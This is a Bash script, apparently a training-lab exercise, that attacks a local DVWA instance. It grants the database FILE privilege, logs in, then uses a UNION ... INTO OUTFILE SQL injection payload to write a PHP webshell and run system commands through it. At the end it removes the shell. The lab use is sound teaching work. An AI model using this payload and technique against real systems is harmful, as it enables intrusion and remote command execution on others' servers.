#!/bin/bash
# Bonus: SQL Injection -> webshell -> execucao remota de comandos, DENTRO da VM Kali.
# Uso: limactl shell kali bash -s < scripts/executar_sqli_rce.sh
set -uo pipefail

BASE="http://127.0.0.1/dvwa"
JAR=/tmp/dvwa-cookies-rce.txt
# O AppArmor do MariaDB permite escrita em /run/mysqld; publicamos via symlink no webroot.
SHELL_TARGET=/run/mysqld/dvwa-cmd.php
SHELL_LINK=/var/www/html/dvwa/hackable/uploads/cmd.php

echo "===== PREPARACAO DO CENARIO (misconfig) ====="
echo "Concedendo FILE ao usuario da aplicacao e publicando o destino via symlink..."
# O chamador deve rodar como root; se nao, tenta sudo.
run_root() {
  if [ "$(id -u)" -eq 0 ]; then "$@"; else sudo -n "$@"; fi
}
run_root mysql -uroot -e "GRANT FILE ON *.* TO 'dvwa'@'localhost'; FLUSH PRIVILEGES;"
run_root rm -f "$SHELL_TARGET" "$SHELL_LINK"
run_root ln -s "$SHELL_TARGET" "$SHELL_LINK"

echo
echo "===== LOGIN DVWA ====="
rm -f "$JAR"
HTML=$(curl -s -c "$JAR" "$BASE/login.php")
TOKEN=$(printf '%s' "$HTML" | sed -nE "s/.*name='user_token' value='([^']+)'.*/\1/p" | head -1)
curl -s -b "$JAR" -c "$JAR" -X POST \
  --data-urlencode 'username=admin' \
  --data-urlencode 'password=password' \
  --data-urlencode 'Login=Login' \
  --data-urlencode "user_token=$TOKEN" \
  "$BASE/login.php" -o /dev/null
printf '127.0.0.1\tFALSE\t/\tFALSE\t0\tsecurity\tlow\n' >> "$JAR"

echo
echo "===== TENTATIVA 4 (BONUS) - SQLi -> webshell ====="
PAYLOAD="-1' UNION SELECT '<?php system(\$_GET[\"c\"]); ?>', '' INTO OUTFILE '$SHELL_TARGET'-- -"
echo "Payload:"
echo "  $PAYLOAD"
curl -s -b "$JAR" -G \
  --data-urlencode "id=$PAYLOAD" \
  --data-urlencode 'Submit=Submit' \
  "$BASE/vulnerabilities/sqli/" -o /tmp/sqli-rce-response.html

echo
echo "Arquivo criado no servidor (destino em /run/mysqld):"
ls -l "$SHELL_TARGET" 2>&1 || true
echo "Link publico no webroot:"
ls -l "$SHELL_LINK" 2>&1 || true

echo
echo "Execucao remota de comandos via webshell:"
echo "  c=id            -> $(curl -s "$BASE/hackable/uploads/cmd.php?c=id")"
echo "  c=hostname      -> $(curl -s "$BASE/hackable/uploads/cmd.php?c=hostname")"
echo "  c=whoami        -> $(curl -s "$BASE/hackable/uploads/cmd.php?c=whoami")"
echo "  c=uname -a      -> $(curl -s "$BASE/hackable/uploads/cmd.php?c=uname%20-a")"

echo
echo "Limpando o webshell..."
run_root rm -f "$SHELL_TARGET" "$SHELL_LINK"
echo "OK"
